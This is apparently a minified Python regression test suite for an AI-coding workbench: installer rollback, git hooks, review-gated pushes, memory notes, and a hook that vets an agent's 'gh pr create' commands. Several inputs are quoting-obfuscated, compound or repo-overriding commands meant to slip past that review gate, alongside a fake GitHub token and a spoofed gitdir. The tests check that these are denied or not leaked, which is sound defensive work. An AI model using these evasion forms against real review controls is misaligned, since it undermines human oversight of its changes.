 r=_env(b);z=b/"custom-xdg";A=b/"xdg-hooks";A.mkdir(parents=True);(z/"git").mkdir(parents=True);(z/"git"/_S31).write_text(f"[core]\n\thooksPath = {A}\n");_stub(A/_S3,"#!/bin/sh\necho user_xdg_v2\n");(A/_S8).write_text("#!/bin/sh\necho user_xdg_v1\n");r[_S93]=str(z);r[_S74]=str(b/_S60);B=b/"check-hook-bin";B.mkdir();c=REAL_GIT;_stub(B/_A0,NL.join([_S23,_S81,_S88,"if len(sys.argv) > 1 and sys.argv[1] == 'sandbox':","    ot = Path(os.environ['HOME']) / 'vault' / 'Open Threads.md'","    if ot.is_file():","        ot.write_text('# Concurrent user edit before rollback!\\n', encoding='utf-8')",_F9,"",]),);bz=_run_t([str(REPO/_S5),_S70],dict(r,PATH=f"{B}:{r['PATH']}",WB_SIMULATE_CHECK_FAIL="1"));assert bz.returncode!=0;assert "Concurrent user edit" in(b/_A1/"Open Threads.md").read_text();assert "user_xdg_v2" in(A/_S3).read_text();assert not(A/_C2).exists();r.pop(_S93,None);_inst_ok(r);j=b/_S42/_B5;_stub(j/_S3,"#!/bin/sh\necho user_custom_global_v1\n");_inst_ok(r);_stub(j/_S3,"#!/bin/sh\necho user_custom_global_v2\n");_inst_ok(r);_run_ok([str(REPO/_S5),_S20],r,capture_output=True);assert "user_custom_global_v2" in(j/_S3).read_text();assert "user_custom_global_v1" in(j/_S8).read_text();(j/_S3).unlink();(j/_S8).unlink();_inst_ok(r);d=_lbin(b,_S6);k=_lbin(b,_S7);ab=_lbin(b,_R7);bi=_lbin(b,_S66);v=_lbin(b,_S80);av=_lbin(b,_S14);n=_lbin(b,_S76);an=_lbin(b,_S27);_stub(b/_S22/_A0,"#!/bin/sh\ncat >/dev/null\necho 'Verdict: OK\nClean.'\n");_stub(b/_S22/"agy",AGY_STUB);aw=b/"new-origin.git";a=b/"code"/"r2repo";a.mkdir(parents=True);_run_ok([c,"init","-q",_G5,"-b","main",str(aw)],r);_g(c,a,r,"init","-q","-b","main");_setup_repo_cfg(a,aw,r);(a/"x.rs").write_text("v1\n");_gac(a,r,"A",".");J=subprocess.run([c,"-C",str(a),_S41,"HEAD"],capture_output=True,text=True,check=True).stdout.strip();(a/"x.rs").write_text("v2\n");_g(c,a,r,_S49,"-am","B","-q");D=b/"lfs-uploaded.flag";_stub(a/_S44/_S3,f"#!/bin/sh\ntouch {str(D)!r}\nexit 0\n");_run_ok([d,_S32,"code",_S33,"part",_S30,str(a),_S35,_M0],r,capture_output=True);a6=_run_t([c,"-C",str(a),"push",_S34,"main"],r);assert a6.returncode!=0;assert not D.exists();_run_ok([d,_S32,"code",_S33,"init",_S30,str(a),_S35,"EMPTY..HEAD"],r,capture_output=True);bj=_run_t([c,"-C",str(a),"push","-u",_S34,"main"],r);assert bj.returncode==0 and D.exists();(a/"x.rs").write_text("v1\n");_g(c,a,r,_S49,"-am","C-revert","-q");_run_ok([d,_S32,"code",_S33,"rev",_S30,str(a),_S35,f"{J}..HEAD"],r,capture_output=True);assert _run_c([c,"-C",str(a),"push",_S34,"main"],r).returncode!=0;_run_ok([d,_S32,"code",_S33,"rev-full",_S30,str(a),_S35,_S1],r,capture_output=True);assert _rc0([c,"-C",str(a),"push",_S34,"main"],r);_g(c,a,r,_S49,_Q2,"-q","-m","empty");_run_ok([d,_S32,"code",_S33,"emp",_S30,str(a),_S35,_S1],r,capture_output=True);assert _run_c([c,"-C",str(a),"push",_S34,"main"],r).returncode!=0;sys.path.insert(0,str(REPO/"lib"));import wbvault;importlib.reload(wbvault);K=b/_F0;ct=K/"HistRace.md";bb="# HistRace\n## Next session (start here)\n- **2026-12-26 | New**\n- **2026-12-20 | Old**\n";ct.write_text(bb);bw,_=wbvault.compact_project(str(b/_A1),"HistRace",_after_history_write_hook=lambda:(K/"HistRace - History.md").write_text("# Tampered\n"),);assert bw==4 and ct.read_text()==bb;ac=b/"bare-hub.git";_run_ok([c,"clone","-q",_G5,str(a),str(ac)],r);o=b/"bare-linked-wt";_g(c,ac,r,_S58,"add","-q","-b","bfeat",str(o),"main");(o/_D6).mkdir();(o/_D6/"only.tar.gz").write_bytes(b"UNIQUE_BARE_WT_ARCHIVE");bg=_run_t([v,str(o)],r);assert bg.returncode!=0 and o.is_dir();e=b/"other-dir"/"fix";ao=b/"second-dir"/"fix";e.parent.mkdir(parents=True);ao.parent.mkdir(parents=True);_g(c,a,r,_S58,"add","-q","-b","f1",str(e),"main");_g(c,ac,r,_S58,"add","-q","-b","f2",str(ao),"main");bc=b/_S10/"wt"/"cards.json";bc.parent.mkdir(parents=True,exist_ok=True);bc.write_text(json.dumps({"fix-a":{"path":str(e)},"fix-b":{"path":str(ao)}}));ax=_run_t([v,"fix"],r);assert ax.returncode==2 and "ambiguous" in ax.stderr.lower();ap=b/"png-sec-lab";ap.mkdir();(ap/"meta.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDRtEXtComment\x00ghp_"+(b"R"*30));assert _run_c([av,str(ap),str(b/_S39/"png-out")],r).returncode==3;w=b/"fast-exit-launcher.py";H=b/"sigterm-ignorer.pid";_stub(w,NL.join([_S23,"import signal, subprocess, sys, time","p = subprocess.Popen(['python3', '-c', 'import signal, time; signal.signal(signal.SIGTERM, signal.SIG_IGN); time.sleep(30)'])",f"open({str(H)!r}, 'w').write(str(p.pid))","signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))","time.sleep(30)","",]),);b0=_run_t([bi,_S59,"--timeout","1","--",str(w)],r);assert b0.returncode==124;time.sleep(0.15);I=int(H.read_text().strip())
 try:os.kill(I,0);bp=Path(f"/proc/{I}/stat").read_text(encoding="utf-8",errors=_T5);assert ") Z " in bp
 except ProcessLookupError:pass
 _g(c,a,r,_B8,"-q",_A6,_N5);(a/"m.bin").write_bytes(b"DATA");(a/_C5).write_text(json.dumps({_A5:[{"path":"m.bin",_Q5:"1234"}]}));_gac(a,r,"bad sha","m.bin",_C5);bk=_run_t([ab,_S30,str(a),_G4],r);assert bk.returncode!=0 and _T6 in bk.stderr;_run_ok([an],dict(r,WB_STATUS_BUDGET_MS="0"),capture_output=True);bd=_run_t([an],r);assert "MANIFEST GAP" in bd.stdout and _T6 in bd.stdout;ay=b/"v-orig.git";g=b/_A1;_run_ok([c,"init","-q",_G5,"-b","main",str(ay)],r);_g(c,g,r,"init","-q","-b","main");_setup_repo_cfg(g,ay,r);_gac(g,r,"v1","-A");(g/"Log"/"2026-12-26.md").write_text("# 2026-12-26\n- a\n");_gac(g,r,"v2","-A");_g(c,g,r,"push","-q","-u",_S34,"main");_g(c,g,r,_B8,"-q",_A6,_N5);bq=_run_t([an],r);assert "1 behind" in bq.stdout;p1=subprocess.Popen([n,"add","Same Title Race",_J3,"BODY_PROC_ONE","--cwd",str(a)],env=r,stdout=subprocess.PIPE,stderr=subprocess.PIPE);p2=subprocess.Popen([n,"add","Same Title Race",_J3,"BODY_PROC_TWO","--cwd",str(a)],env=r,stdout=subprocess.PIPE,stderr=subprocess.PIPE);assert p1.wait(timeout=10)==0 and p2.wait(timeout=10)==0;F=b/_S26;_r="\n".join(p.read_text()for p in F.glob("*.md")if p.name!="MEMORY.md");assert "BODY_PROC_ONE" in _r and "BODY_PROC_TWO" in _r;bo=(F/"MEMORY.md").read_text();assert bo.count("Same Title Race")==2;(a/_C5).write_text(json.dumps({_A5:[{"path":"m.bin",_Q5:None}]}));(a/_S55).write_text(json.dumps({"files":["m.bin"],_A5:[]}));_gac(a,r,"null sha and empty archive assets",_C5,_S55);aq=_run_t([ab,_S30,str(a),_G4],r);assert aq.returncode!=0 and _T6 in aq.stderr and _S55 in aq.stderr;_g(c,a,r,"rm","-q",_C5,_S55);_g(c,a,r,_S49,"-q","-m","clean manifests");_g(c,str(a),dict(r,REVIEW_SKIP="seed"),"push","-q",_S34,"main");(a/"Cargo.lock").write_text("# lockfile v2\n");_gac(a,r,"lockfile update","Cargo.lock");_stub(b/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Blocker\\n- Broken\\n'\n");_run_ok([d,_S9,_A0,_S32,"code",_S33,"contra",_S30,str(a),_S35,_S1],r,capture_output=True);assert _run_c([c,"-C",str(a),"push",_S34,"main"],r).returncode!=0;q=b/"r2-notes.md";q.write_text("notes\n");_stub(b/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n'\n");_run_ok([d,_S9,_A0,_S32,"code",_S33,"bare-iss",_S30,str(a),_S35,_S1,_S73,"2",_S84,str(q)],r,capture_output=True);assert _run_c([c,"-C",str(a),"push",_S34,"main"],r).returncode!=0;_stub(b/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\nLockfile clean.\\n'\n");_run_ok([d,_S9,_A0,_S32,"code",_S33,"lock-bad",_S30,str(a),_S35,_S1],r,capture_output=True);assert _run_c([c,"-C",str(a),"push",_S34,"main"],r).returncode!=0;_stub(b/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n'\n");_run_ok([d,_S9,_A0,_S32,"code",_S33,"lock-ok",_S30,str(a),_S35,_S1],r,capture_output=True);assert _rc0([c,"-C",str(a),"push",_S34,"main"],r);bl=K/"FenceHist.md";be=K/"FenceHist - History.md";bl.write_text("# FenceHist\n## Next session (start here)\n- **2026-12-26 | Keep**\n- **2026-12-21 | Arch**\n");be.write_text("# FenceHist - History\n```md\n## Archived Next-Session Blocks\nDO_NOT_INSERT_INSIDE_FENCE\n```\n## Archived Next-Session Blocks\n- **2026-12-19 | Prior**\n");bx,_=wbvault.compact_project(str(b/_A1),"FenceHist");assert bx==0;ae=be.read_text();assert "```md\n## Archived Next-Session Blocks\nDO_NOT_INSERT_INSIDE_FENCE\n```" in ae;assert "2026-12-21 | Arch" in ae;f=b/"sep-tx-home";f.mkdir();x=_env(f);x[_S74]=str(f/_S60);(f/_S45).write_text("[user]\n\tname = U\n\temail = u@example.com\n");ar=f/"xdg-c";C=f/"xhooks";C.mkdir(parents=True);(ar/"git").mkdir(parents=True);(ar/"git"/_S31).write_text(f"[core]\n\thooksPath = {C}\n");_stub(C/_S3,"#!/bin/sh\necho xdg_kept\n");x[_S93]=str(ar);assert _rc0([str(REPO/_S5)],dict(x,WB_INSTALL_TX_ID="sep-tx-10"));assert(f/_S22/_S66).is_file();ah=_run_t([str(REPO/_S5),_A4],dict(x,WB_INSTALL_TX_ID="sep-tx-10",WB_SIMULATE_CHECK_FAIL="1"));assert ah.returncode!=0 and "rolling back" in ah.stderr.lower();assert not(f/_S22/_S66).exists();assert "xdg_kept" in(C/_S3).read_text();at=Path((e/".git").read_text().splitlines()[0].split("gitdir:",1)[1].strip());(e/"dist").mkdir(exist_ok=True);(e/"dist"/"pkg.tar.gz").write_bytes(b"PKG_IN_DUP");by=_run_t([v,str(e),_S96,str(at/"saved")],r);assert by.returncode!=0 and e.is_dir();_w=b/"empty-lab";_w.mkdir();(_w/"scratch.tmp").write_bytes(b"excluded");assert _run_c([av,str(_w),str(b/_S39/"emp-out")],r).returncode==2;(a/"Cargo.lock").write_text("# lockfile v3\n");_g(c,a,r,_S49,"-am","lock v3","-q");_stub(b/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n'\n");_run_ok([d,_S9,_A0,_S32,"code",_S33,"inc",_S30,str(a),_S35,_S1,_S73,"2",_S84,str(q)],r,capture_output=True);assert _run_c([c,"-C",str(a),"push",_S34,"main"],r).returncode!=0;bm=str(b/_S4/_S43);_run_ok([d,_S9,_A0,_S32,"plan",_S33,"p",_S92,str(q)],dict(r,CLAUDE_SESSION_ID="pr-s1"),capture_output=True);br=_run_t([bm],r,input=json.dumps({_S13:"pr-s1","cwd":str(a),_S19:"Bash",_S15:{_S36:_S72}}));assert "deny" in br.stdout;l=b/_S39/"nested-code-repo";_t=b/"nested-vbare.git";l.mkdir(parents=True);_run_ok([c,"init","-q",_G5,"-b","main",str(_t)],r);_g(c,l,r,"init","-q","-b","main");_setup_repo_cfg(l,_t,r);(l/"s.rs").write_text(_F1);_gac(l,r,"nested",".");assert _run_c([c,"-C",str(l),"push",_S34,"main"],r).returncode!=0;bs=_run_t([bi,_S59,"--timeout","0.4","--",str(w)],r);assert bs.returncode==124
 for bt in("nan","inf","-1","0"):assert _run_c([bi,_S59,"--timeout",bt,"--",str(w)],r).returncode==2
 _l=b/"dist-collision-parent";s=_l/"dist";_l.mkdir(parents=True);_g(c,a,r,_S58,"add","-q","-b","dist-col",str(s),"main");(s/"dist").mkdir();(s/"dist"/"pkg.zip").write_bytes(b"COLLIDING_ZIP");bu=_run_t([v,str(s),_S96,str(_l)],r);assert bu.returncode!=0 and(s/"dist"/"pkg.zip").is_file();h=b/"conc-edit-home";h.mkdir();y=_env(h);y[_S74]=str(h/_S60);y["WB_INSTALL_TX_ID"]="conc-tx-12";assert _rc0([str(REPO/_S5)],y);(h/_S45).write_text((h/_S45).read_text()+"[alias]\n\tst = status\n");a7=_run_t([str(REPO/_S5),_A4],dict(y,WB_SIMULATE_CHECK_FAIL="1"));assert a7.returncode!=0;ai=(h/_S45).read_text();assert "st = status" in ai and "hooksPath" not in ai;assert not(h/_S22/_S66).exists()
 for a8 in("gh -Rowner/repo pr create --title t","gh pr create -Hfork:feat --title t"):bn=_run_t([bm],r,input=json.dumps({_S13:"pr-s1","cwd":str(a),_S19:"Bash",_S15:{_S36:a8}}));assert "deny" in bn.stdout
 m=b/"aba-hooks";m.mkdir();_g(c,a,r,_S31,_S2,str(m));_stub(m/_S3,"#!/bin/sh\necho HOOK_A\n");_run_ok([k,_S38,_S30,str(a)],r,capture_output=True);_stub(m/_S3,"#!/bin/sh\necho HOOK_B\n");_run_ok([k,_S38,_S30,str(a)],r,capture_output=True);_stub(m/_S3,"#!/bin/sh\necho HOOK_A\n");_run_ok([k,_S38,_S30,str(a)],r,capture_output=True);_run_ok([k,_S20,_S30,str(a)],r,capture_output=True);assert "HOOK_A" in(m/_S3).read_text();_g(c,a,r,_S31,_S89,_S2);aj=_run_t([k,_S20,_S30,str(a)],r);assert aj.returncode==2 and "globally inherited" in aj.stderr;assert(b/_S42/_B5/_S3).is_file();af=b/"sym-cfg-home";(af/_Q0).mkdir(parents=True);a9=b/"external-user-notes.md";a9.write_text("# Untouched external notes\n");(af/_Q0/"GEMINI.md").symlink_to(a9);ba=_run_t([str(REPO/_S5)],_env(af));assert ba.returncode!=0;assert a9.read_text()=="# Untouched external notes\n";az=b/"fifo_cand.png";os.mkfifo(az);ag=_run_t([d,_S32,_C1,_S33,"fifo",_D2,str(az)],r,timeout=5);assert ag.returncode==2 and "non-regular" in ag.stderr;(a/"Cargo.lock").write_text("# lockfile v4\n");_g(c,a,r,_S49,"-am","lock v4","-q");_stub(b/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Blocker\\n- Real bug\\n### Blocker\\nNone\\n### Minor\\n- nit\\n'\n");_run_ok([d,_S9,_A0,_S32,"code",_S33,"dup-blk",_S30,str(a),_S35,_S1,_S73,"2",_S84,str(q)],r,capture_output=True);assert _run_c([c,"-C",str(a),"push",_S34,"main"],r).returncode!=0
 for a0 in("git switch main && gh pr create --title t","GH_REPO=other/repo gh pr create --title t","cd /tmp; gh pr create --title t",):bv=_run_t([bm],r,input=json.dumps({_S13:"pr-cmp","cwd":str(a),_S19:"Bash",_S15:{_S36:a0}}));assert "deny" in bv.stdout
 a1=str(b/_S42/_B5);_g(c,a,r,_S31,_S37,_S2,a1);_z=_run_t([k,_S20,_S30,str(a)],r);assert _z.returncode==2 and "globally inherited" in _z.stderr;_g(c,a,r,_S31,_S37,_S89,_S2);au=_load_script("wbmemory_r3",REPO/"lib"/"wbmemory.py");_x=b/"spoof-wt";_x.mkdir();a2=_run_ok([c,"-C",str(a),_S41,"--git-common-dir"],r,capture_output=True,text=True).stdout.strip();E=Path(os.path.realpath(os.path.join(str(a),a2)))/"worktrees"/"nonexistent-spoof";E.mkdir(parents=True,exist_ok=True);(_x/".git").write_text(f"gitdir: {E}\n");assert au.fast_git_common_dir(_x)=="";import re;n=_lbin(b,_S76);t=b/"code";t.mkdir(exist_ok=True);u=b/_D5;_y=re.sub(_S77,"-",str(t.resolve()));(u/_y/_S99).mkdir(parents=True,exist_ok=True);(u/_y/_M2).write_text(json.dumps({"cwd":str(t.resolve())})+"\n");(u/_y/_S99/"feedback_root_style.md").write_text("---\nname: Root workbench note\ndescription: Global style note\ntype: feedback\n---\nKeep answers terse.\n",);ak=_run_t([n,_C4,_T1,_S90,str(u),_Q1,str(t)],r);assert ak.returncode==0 and _H7 in ak.stdout;a3=_run_t([n,_C4,_E9,_H7,_S90,str(u),_Q1,str(t)],r);assert a3.returncode==0;a4=(b/_S26/"feedback_root_style.md").read_text();assert "scope: global" in a4;bh=_load_script("wbrun_r3",REPO/"bin"/_S66);a5=NL.join([f"warning: unused variable `x_{i}`\n  --> src/lib.rs:{i}:9" for i in range(1,180)]+["error[E0425]: cannot find value `missing_sym` in this scope","  --> src/main.rs:42:5"]);G,_=bh.filter_cargo_output(a5);assert any("missing_sym" in ln for ln in G)
def test_r03_reg(tmp_path:Path):
 tp=tmp_path;import hashlib;import re;g=_ec(tp);a=REAL_GIT;(tp/_S22).mkdir(parents=True,exist_ok=True);(tp/".claude").mkdir(parents=True,exist_ok=True);(tp/".claude"/"CLAUDE.md").write_text("# Original Claude Notes\n");n=tp/"r3-check-bin";n.mkdir();_stub(n/"orca",NL.join([_S23,_S81,_S88,_S46,"    print('orca worktree skills terminal 1.0.0')",_E6,_S56,"    h = Path(os.environ['HOME'])","    (h / '.local' / 'bin' / 'user-concurrent-tool').write_text('#!/bin/sh\\necho hi\\n', encoding='utf-8')","    (h / '.claude' / 'CLAUDE.md').write_text('# Concurrent Claude Edit Mid-Install!\\n', encoding='utf-8')",_F9,"",]),);X=_run_t([str(REPO/_S5),_S70],dict(g,PATH=f"{n}:{g['PATH']}",WB_SIMULATE_CHECK_FAIL="1"));assert X.returncode!=0;assert(tp/_S22/"user-concurrent-tool").is_file();assert "Concurrent Claude Edit Mid-Install!" in(tp/".claude"/"CLAUDE.md").read_text();assert not(tp/_S22/_S66).exists();_inst_ok(g);cr=_lbin(tp,_S6);F=str(tp/_S4/_S43);K=_lbin(tp,_S14);G=_lbin(tp,_S76);Y=_lbin(tp,_F8);P=_lbin(tp,_S27);Q=tp/"origin-r3.git";b=tp/"code"/"proj-r3";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(Q,g);_run_ok([a,"init","-q","-b","main",str(b)],g);_setup_repo_cfg(b,Q,g);(b/_S67).write_text(_S85);_gac(b,g,"init",".");_push_seed(b,g,"main");t=_load_script("wbmemory_r3_b1",REPO/"lib"/"wbmemory.py");_run_ok([G,"add","Secret Proj Note",_R1,"cargo,rust",_J3,"PRIVATE_PROJ_SECRET_BODY","--cwd",str(b)],g,capture_output=True);j=tp/"evil-checkout";h=tp/"evil-admin-outside-worktrees";j.mkdir();(h/"objects").mkdir(parents=True);(h/"HEAD").write_text("ref: refs/heads/main\n");(j/".git").write_text(f"gitdir: {h}\n");(h/"gitdir").write_text(f"{j/'.git'}\n");(h/"commondir").write_text(f"{(b/'.git').resolve()}\n");assert t.fast_git_common_dir(j)=="";T=str(tp/_S4/_S71);V=_run_t([_E8,T],g,input=json.dumps({_S13:"s-evil","cwd":str(j),_A9:"run cargo rust build"}));assert "PRIVATE_PROJ_SECRET_BODY" not in V.stdout;_stub_cdx_ok(tp);_g(a,b,g,_S21,"-q","-b","feat-pr");(b/_S67).write_text(_J5);_g(a,b,g,_S49,"-am","feat v2","-q");_run_ok([cr,_S9,_A0,_S32,"code",_S33,"pr-ok",_S30,str(b),_S35,_S1],g,capture_output=True);J=_run_t([F],g,input=json.dumps({_S13:"pr-pos","cwd":str(b),_S19:"Bash",_S15:{_S36:"gh pr create --title 'Fix A; B' --body \"Row 1 | Row 2\n> quote < tag\""},}));assert J.returncode==0 and J.stdout=="";c=tp/"other-clone";_run_ok([a,"clone","-q",str(Q),str(c)],g);_g(a,c,g,_S31,_S50,_B3);_g(a,c,g,_S31,_S52,"T");_g(a,c,g,_S21,"-q","-b","feat-pr");(c/"unreviewed.rs").write_text("pub fn bad() {}\n");_gac(c,g,"remote unreviewed",".");_g(a,str(c),dict(g,REVIEW_SKIP="seed"),"push","-q",_S34,"feat-pr")
 for C in("gh pr create --title 'implicit divergent remote head'","gh pr create --head feat-pr --title 'explicit head'","gh pr create -H feat-pr --title 'short head'","gh pr create --head=feat-pr --title 'eq head'","gh 'pr' create --head feat-pr --title 'quoted subcommand'","git status && gh pr create --title 'compound'","gh pr create --title 'redir' > /tmp/pr.out","gh pr create --title 'in-redir' < /dev/null","GH_REPO=other/repo gh pr create --title 'env repo'",):A=_run_t([F],g,input=json.dumps({_S13:"pr-pos","cwd":str(b),_S19:"Bash",_S15:{_S36:C}}));assert "deny" in(A.stdout+A.stderr).lower()or A.returncode==2
 _g(a,b,g,_S21,"-q","-b","feat-unrev","main");(b/_S67).write_text("pub fn v() -> i32 { 99 }\n");_g(a,b,g,_S49,"-am","unrev 99","-q");o=_run_t([F],g,input=json.dumps({_S13:"pr-unrev","cwd":str(b),_S19:"Bash",_S15:{_S36:"gh 'pr' \"create\" --title t"}}));assert "deny" in(o.stdout+o.stderr).lower()or o.returncode==2;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 u=_load_script("wbverify_r3",REPO/"lib"/_J0);U=_load_script("cr_r3",REPO/"bin"/_S6);_g(a,b,g,_S21,"-q","main");m=b"VERIFIED_GOOD_ASSET\n";H=b"CORRUPTED_OUTGOING_ASSET\n";L=hashlib.sha256(m).hexdigest();(b/_Q7).write_bytes(H);(b/_S69).write_text(f"{L}  mesh.bin\n");_gac(b,g,"bad asset",_Q7,_S69);R=_run_ok([a,"-C",str(b),_S41,"HEAD:mesh.bin"],g,capture_output=True,text=True).stdout.strip();M=_run_ok([a,"-C",str(b),"hash-object","-w","--stdin"],g,input=m,capture_output=True).stdout.decode().strip();_g(a,b,g,_T5,R,M);D=u.verify_committed_tree_manifests(str(b),rev="HEAD",verify_hashes=True);assert not D["ok"]and any("mismatch" in e.lower()for e in D["errors"]);_lbl,w=U.read_diff(str(b),_M0);assert "CORRUPTED_OUTGOING_ASSET" in w;assert _run_c([a,"-C",str(b),"push",_S34,"main"],dict(g,REVIEW_SKIP="test-replace")).returncode!=0;_g(a,b,g,_B8,_A6,_N5);(b/_S67).write_text("pub fn v() -> i32 { 3 }\n");_g(a,b,g,_S49,"-am","main ahead +1","-q");_g(a,b,g,_S21,"-q","-b","feat-sync",_S48);_push_seed(b,g,"feat-sync");q=_run_t([P],g);assert q.returncode==0;assert "main +1 ahead of origin/main" in q.stdout
 for r in("bad\\slash.png","C:drive.png"):l=tp/f"lab-{hashlib.md5(r.encode()).hexdigest()[:6]}";l.mkdir();(l/r).write_bytes(b"PNGDATA");E=_run_t([K,str(l),str(tp/_S39/l.name)],g);assert E.returncode==2
 s=_load_script("wbrun_r3_bound",REPO/"bin"/_S66)
 for v in(138,139,140,141,200):W=[f"warning: warn_{i}" for i in range(v)]+["error[E0425]: cannot find value `critical_sym` in this scope","  --> src/main.rs:42:5","   |","42 |     critical_sym();",];B,_=s.filter_cargo_output(NL.join(W));assert len(B)<=s.MAX_PRINT_LINES;assert any("error[E0425]: cannot find value `critical_sym`" in x for x in B);assert any("--> src/main.rs:42:5" in x for x in B)
 d=tp/"ro-preview-home";(d/_F0).mkdir(parents=True);(d/_F0/"TopicA.md").write_text("# TopicA\n\n## Next session (start here)\n\n### 2026-12-26\n- new\n\n### 2026-12-20\n- old\n",);(d/"code"/"demo").mkdir(parents=True);z=_env(d);_run_ok([a,"init","-q","-b","main",str(d/"code"/"demo")],z);k=d/_D5/re.sub(_S77,"-",str((d/"code"/"demo").resolve()))/_S99;k.mkdir(parents=True);(k.parent/_M2).write_text(json.dumps({"cwd":str((d/"code"/"demo").resolve())})+"\n");(k/"note.md").write_text("---\nname: N\ntype: feedback\n---\nbody\n")
 def _tree_inventory(root:Path):return sorted(str(p.relative_to(root))for p in root.rglob("*"))
 I=_tree_inventory(d);N=_run_t([str(REPO/"bin"/_S76),_C4,_T1,_S90,str(d/_D5),_Q1,str(d/"code")],z);assert N.returncode==0;y=_run_t([str(REPO/"bin"/_F8),"TopicA",_C9],z);assert y.returncode==0 and "[dry-run]" in y.stdout;O=_tree_inventory(d);assert I==O
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  S=_load_script("wbs_r3",REPO/"bin"/_S27);_g(a,b,g,"pack-refs","--all");f=b/".git"/"refs"/"heads"/"locked_ns";f.mkdir(parents=True,exist_ok=True);(f/"b").write_text("0"*40+"\n");os.chmod(f,0o000)
  try:assert S._read_refs_pure_python(str((b/".git").resolve()),{})is None
  finally:os.chmod(f,0o755);import shutil as _sh;_sh.rmtree(f)
def test_r04_reg(tmp_path:Path):
 tp=tmp_path;import base64;import hashlib;import shutil as _sh;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 a=_ec(tp);c=REAL_GIT;_inst_ok(a);cr=_lbin(tp,_S6);i=str(tp/_S4/_S43);j=_lbin(tp,_S14);ad=_lbin(tp,_S76);g=_lbin(tp,_S27);_s=_lbin(tp,_S7);s=tp/"origin-r4.git";b=tp/"code"/"proj-r4";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(s,a);_run_ok([c,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,s,a);(b/_S67).write_text(_S85);_gac(b,a,"init",".");_push_seed(b,a,"main");_t=_load_script("wbverify_r4",REPO/"lib"/_J0);(b/_S69).write_text("a"*64+"  missing_asset.glb\n");_gac(b,a,"missing asset sums",_S69);ag=_run_ok([c,"-C",str(b),_S41,"HEAD:SHA256SUMS"],a,capture_output=True,text=True).stdout.strip();ae=_run_ok([c,"-C",str(b),"hash-object","-w","--stdin"],a,input=b"",capture_output=True).stdout.decode().strip();_g(c,b,a,_T5,ag,ae);C=_t.verify_committed_tree_manifests(str(b),rev="HEAD",verify_hashes=True);assert not C["ok"]and any("missing_asset.glb" in e for e in C["errors"]);assert _run_c([c,"-C",str(b),"push",_S34,"main"],dict(a,REVIEW_SKIP="test-mrep")).returncode!=0;_g(c,b,a,_B8,_A6,_N5);au=_load_script("install_r4",REPO/_D8);d=tp/"fail-stage-home";(d/_S83/_S6).mkdir(parents=True);h=d/_S83/_S6/_S53;h.write_text(_K3);os.chmod(h,0o640);(d/_S22).mkdir(parents=True);k=tp/"ext-bin-target";k.write_text("#!/bin/sh\necho orig\n");(d/_S22/_S27).symlink_to(k);(d/_S60).mkdir(parents=True);(d/_S60/_E0).write_text("# Custom Codex Preface\n");os.chmod(d/_S60/_E0,0o600);G=_run_t([str(REPO/_S5)],dict(_env(d),CODEX_HOME=str(d/_S60)));assert G.returncode!=0 and "refusing to overwrite skill" in G.stderr and h.read_text()==_K3;H=d/_S47;H.parent.mkdir(parents=True,exist_ok=True);H.write_text(json.dumps({'files':[str(d/_S22/_S27)],'file_links':{str(d/_S22/_S27):str(k)},_Q4:[str(h.parent)],_T3:{str(h.parent):{_S53:hashlib.sha256(h.read_bytes()).hexdigest()}}}))
 for aa in("copytree","swap_after_move","copy2","upsert_write"):am=_run_t([str(REPO/_S5)],dict(_env(d),CODEX_HOME=str(d/_S60),WB_SIMULATE_WRITE_FAIL=aa));assert am.returncode!=0 and "Simulated" in am.stderr;assert h.read_text()==_K3;assert(h.stat().st_mode&0o777)==0o640;assert(d/_S22/_S27).is_symlink();assert os.readlink(d/_S22/_S27)==str(k);assert(d/_S60/_E0).read_text()=="# Custom Codex Preface\n";assert((d/_S60/_E0).stat().st_mode&0o777)==0o600
 _g(c,b,a,_S21,"-q","-b","feat-r4");(b/_S67).write_text("pub fn v() -> i32 { 4 }\n");_g(c,b,a,_S49,"-am","feat r4","-q")
 for _p in("gh pr cre'ate' --title t","g'h' p\"r\" cre'ate' --title t",f">{tp/'redir.out'} gh pr create --title t",):l=_run_t([i],a,input=json.dumps({_S13:"r4-nm","cwd":str(b),_S19:"Bash",_S15:{_S36:_p}}));assert "deny" in(l.stdout+l.stderr).lower()or l.returncode==2
 _stub_cdx_ok(tp);_run_ok([cr,_S9,_A0,_S32,"code",_S33,"r4-ok",_S30,str(b),_S35,_S1],a,capture_output=True);t=_run_t([i],a,input=json.dumps({_S13:"r4-ok","cwd":str(b),_S19:"Bash",_S15:{_S36:"gh pr create --title 'Clean PR' --body \"Zero-cost $0 API review\""}}));assert t.returncode==0 and t.stdout==""
 for _w in('gh pr create "$EXTRA_FLAG" --title t','gh pr create --head "$OTHER_BRANCH" --title t','gh pr create --repo="$OTHER_REPO" --title t','gh pr create $UNQUOTED_ARGS --title t',):m=_run_t([i],a,input=json.dumps({_S13:"r4-ok","cwd":str(b),_S19:"Bash",_S15:{_S36:_w}}));assert "deny" in(m.stdout+m.stderr).lower()or m.returncode==2
